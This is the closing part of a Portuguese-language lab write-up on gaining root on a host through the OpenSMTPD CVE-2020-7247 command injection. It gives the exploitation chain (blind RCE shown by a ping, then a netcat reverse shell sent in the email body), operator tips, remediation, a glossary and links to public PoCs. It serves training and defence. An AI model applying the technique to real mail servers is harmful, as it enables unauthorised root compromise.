| `head -20` | Limita a vinte linhas | A saída relevante cabe nesse intervalo |
| `strings` | Extrai strings imprimíveis do binário | Confirma a versão embutida |
| `grep -E` | Filtra produto/versão | Reduz ruído do binário |
| `find /usr/local/etc /etc` com `-iname` | Descobre o arquivo de configuração | Evita supor caminho de instalação customizada |
| `sed -n '1,160p'` | Exibe a configuração descoberta | Verifica escuta e regras de entrega |

### Saída obtida

```text
version: OpenSMTPD 6.6.1p1
usage: smtpd [-dFhnv] [-D macro=value] [-f file] [-P system] [-T trace]
214-%s This is OpenSMTPD
version: OpenSMTPD 6.6.1p1
/usr/local/etc/smtpd.conf

table aliases file:/etc/mail/aliases
listen on 0.0.0.0
action "local" mbox alias <aliases>
action "relay" relay
match for local action "local"
match from local for any action "relay"
match from any for any action "local"
```

### O que observar

- A versão real é `6.6.1p1`, dentro da faixa vulnerável `< 6.6.2`.
- `listen on 0.0.0.0` expõe SMTP remotamente.
- `match from any for any action "local"` permite que remetentes externos alcancem o MDA local.
- `action "local" mbox` corresponde ao cenário vulnerável descrito no advisory.

## Causa-raiz e correção

| Achado | Causa-raiz | Impacto observado | Correção recomendada |
|---|---|---|---|
| CVE-2020-7247 | `smtp_mailaddr()` aceitava *local part* inválido quando o domínio estava vazio; metacaracteres alcançavam `/bin/sh -c` | RCE remota não autenticada como `root` | Atualizar OpenSMTPD para `6.6.2` ou superior e aplicar patches do fornecedor |
| SMTP exposto | `listen on 0.0.0.0` e entrega local a partir de qualquer origem | Vetor acessível pela VPN/rede | Restringir interface/origens por firewall e revisar regras `match` |
| SMB anônimo | Share `backups` permitia sessão sem senha | Exposição de nomes de contas e estrutura do sistema | Desativar guest, exigir autenticação e revisar ACLs |
| Stack antiga | Ubuntu 18.04.4, nginx 1.14.0 e OpenSSH 7.6p1 | Superfície adicional e risco de falhas antigas | Atualizar o sistema e manter ciclo de patches/inventário |

## Cadeia de exploração

```text
192.168.135.71 alcançável
  -> Nmap: TCP/22,25,80,445
  -> SMTP: banner OpenSMTPD / hostname bratarina
  -> Searchsploit: EDB-47984 / CVE-2020-7247
  -> reverse shell direto rejeitado por caractere &
  -> ping injetado em MAIL FROM gera callback ICMP
  -> RCE cega confirmada
  -> pesquisa GitHub confirma técnica do corpo do e-mail
  -> Metasploit envia comment slide + FIFO/netcat no DATA
  -> callback TCP/80
  -> uid=0(root)
  ⇒ /root/proof.txt
```

## Checklist final — o que um humano deveria SEMPRE observar

- [x] Confirmar a interface e o IP de callback antes de criar payload.
- [x] Escanear todas as portas antes de focar no serviço indicado pelo lab.
- [x] Separar produto confirmado de versão presumida.
- [x] Ler o PoC antes de executá-lo e entender onde o argumento entra.
- [x] Interpretar a resposta SMTP: `250` aceitou; `503` revela o caractere problemático.
- [x] Usar callback simples, como ICMP, para provar RCE cega antes de culpar a CVE.
- [x] Respeitar o limite de 64 caracteres do *local part*.
- [x] Quando o campo filtra metacaracteres, mover o payload grande para o corpo do e-mail.
- [x] Iniciar o handler antes da entrega final da mensagem.
- [x] Validar acesso com `id`, não apenas com um prompt visual.
- [x] Descobrir o arquivo de prova com `ls`/`find` antes de usar `cat`.
- [x] Confirmar a versão diretamente no alvo após obter acesso.
- [x] Registrar falhas e explicar por que o método seguinte foi escolhido.

## Glossário

| Termo | Definição |
|---|---|
| ACL | Lista de controle de acesso que define quem pode ler, gravar ou executar um recurso |
| API | Interface programática usada aqui para pesquisar repositórios no GitHub |
| BPF | Linguagem de filtro usada pelo tcpdump para selecionar pacotes |
| Callback | Conexão ou pacote iniciado pelo alvo em direção ao atacante |
| CVE | Identificador padronizado de uma vulnerabilidade pública |
| EDB-ID | Identificador de um exploit na base Exploit-DB |
| ESMTP | Extensão moderna do protocolo SMTP |
| FIFO | Canal nomeado no sistema de arquivos; o payload o usou para ligar entrada e saída do shell |
| Framing SMTP | Ordem, terminações de linha e limites que estruturam comandos e corpo de uma sessão SMTP |
| Handler | Listener gerenciado pelo framework para receber uma sessão reversa |
| ICMP | Protocolo usado pelo `ping` e pela prova de RCE cega |
| IPC | Mecanismo de comunicação entre processos; também nome do share especial `IPC$` do SMB |
| Local part | Parte do endereço de e-mail antes de `@` |
| MDA | Mail Delivery Agent; processo que entrega mensagens à caixa postal local |
| Metacaractere | Caractere com significado especial para o shell, como `;`, `|`, `<`, `>` e `&` |
| Nmap | Scanner de rede usado para descobrir portas, serviços e versões |
| NSE | Nmap Scripting Engine, motor de scripts do Nmap |
| NVD | National Vulnerability Database, base pública de vulnerabilidades |
| PoC | Proof of Concept; código mínimo que demonstra uma falha |
| RCE | Remote Code Execution; execução de comandos a distância |
| RCE cega | Execução sem receber stdout diretamente; confirmada por efeito externo |
| Reverse shell | Shell no qual o alvo inicia a conexão de volta ao atacante |
| Root | Conta administrativa de UID 0 em Unix/Linux |
| SMB | Protocolo de compartilhamento de arquivos e impressoras |
| SMTP | Protocolo de transporte de e-mail |
| SYN scan | Scan que envia SYN e interpreta a resposta sem completar a conexão TCP inteira |
| TCP | Protocolo de transporte orientado a conexão usado por SMTP, HTTP, SSH e SMB |
| UID/GID | Identificadores numéricos de usuário e grupo |
| VPN | Túnel de rede que conecta o atacante ao ambiente autorizado do lab |

## Referências

- Advisory técnico Qualys/oss-sec: https://seclists.org/oss-sec/2020/q1/40
- NVD — CVE-2020-7247: https://nvd.nist.gov/vuln/detail/CVE-2020-7247
- Exploit-DB EDB-47984: https://www.exploit-db.com/exploits/47984
- Módulo Metasploit no catálogo Rapid7: https://www.rapid7.com/db/modules/exploit/unix/smtp/opensmtpd_mail_from_rce/
- PoC QTranspose: https://github.com/QTranspose/CVE-2020-7247-exploit
- PoC FiroSolutions: https://github.com/FiroSolutions/cve-2020-7247-exploit
- PoC r0lh: https://github.com/r0lh/CVE-2020-7247

## Auditoria do documento

| Bloco | Item | Status | Ação tomada |
|---|---|---|---|
| A | A1 Frontmatter | ✅ | Campos obrigatórios preenchidos |
| A | A2 Índice | ✅ | Links para todas as fases principais |
| A | A3 Pré-requisitos | ✅ | Ferramentas, IPs e porta listados antes da Fase 1 |
| A | A4 Como pensar | ✅ | Fluxo mental incluído antes dos comandos |
| A | A5 Glossário | ✅ | Termos técnicos definidos |
| A | A6 Checklist final | ✅ | Checklist operacional incluído |
| A | A7 Causa-raiz e correção | ✅ | Tabela incluída |
| B | B1 Decisões sem suporte | ✅ | Hipóteses, comandos e saídas aparecem antes das decisões |
| B | B2 Variáveis de shell | ✅ | Comandos usam os IPs e valores reais |
| B | B3 Saídas truncadas | ✅ | Truncamentos possuem aviso explícito |
| B | B4 Tabelas de parâmetros | ✅ | Comandos novos possuem explicação |
| B | B5 Caminhos sem descoberta | ✅ | `passwd.bak`, binário, configuração e prova foram revelados antes da leitura |
| B | B6 Scripts externos | ✅ | PoCs Python executados foram incluídos integralmente |
| B | B7 Operações destrutivas | ✅ | FIFO temporário possui aviso inline |
| B | B8 Fontes sem URL | ✅ | Decisões baseadas em Exploit-DB, CVE/NVD e GitHub apontam para URLs completas; ocorrências em metadados, comandos e saídas são evidência literal, não citação |
| C | C1/C2 Glossário | ✅ | Acrônimos e conceitos usados foram revisados |
| D | D1 Ordem linear | ✅ | Resultados aparecem antes de serem consumidos |
| D | D2 Flags/provas | ✅ | `ls` e `find` precedem `cat /root/proof.txt` |
| E | E1 Objetivo das ferramentas | ✅ | Cada ferramenta é introduzida com linha `Objetivo:` |
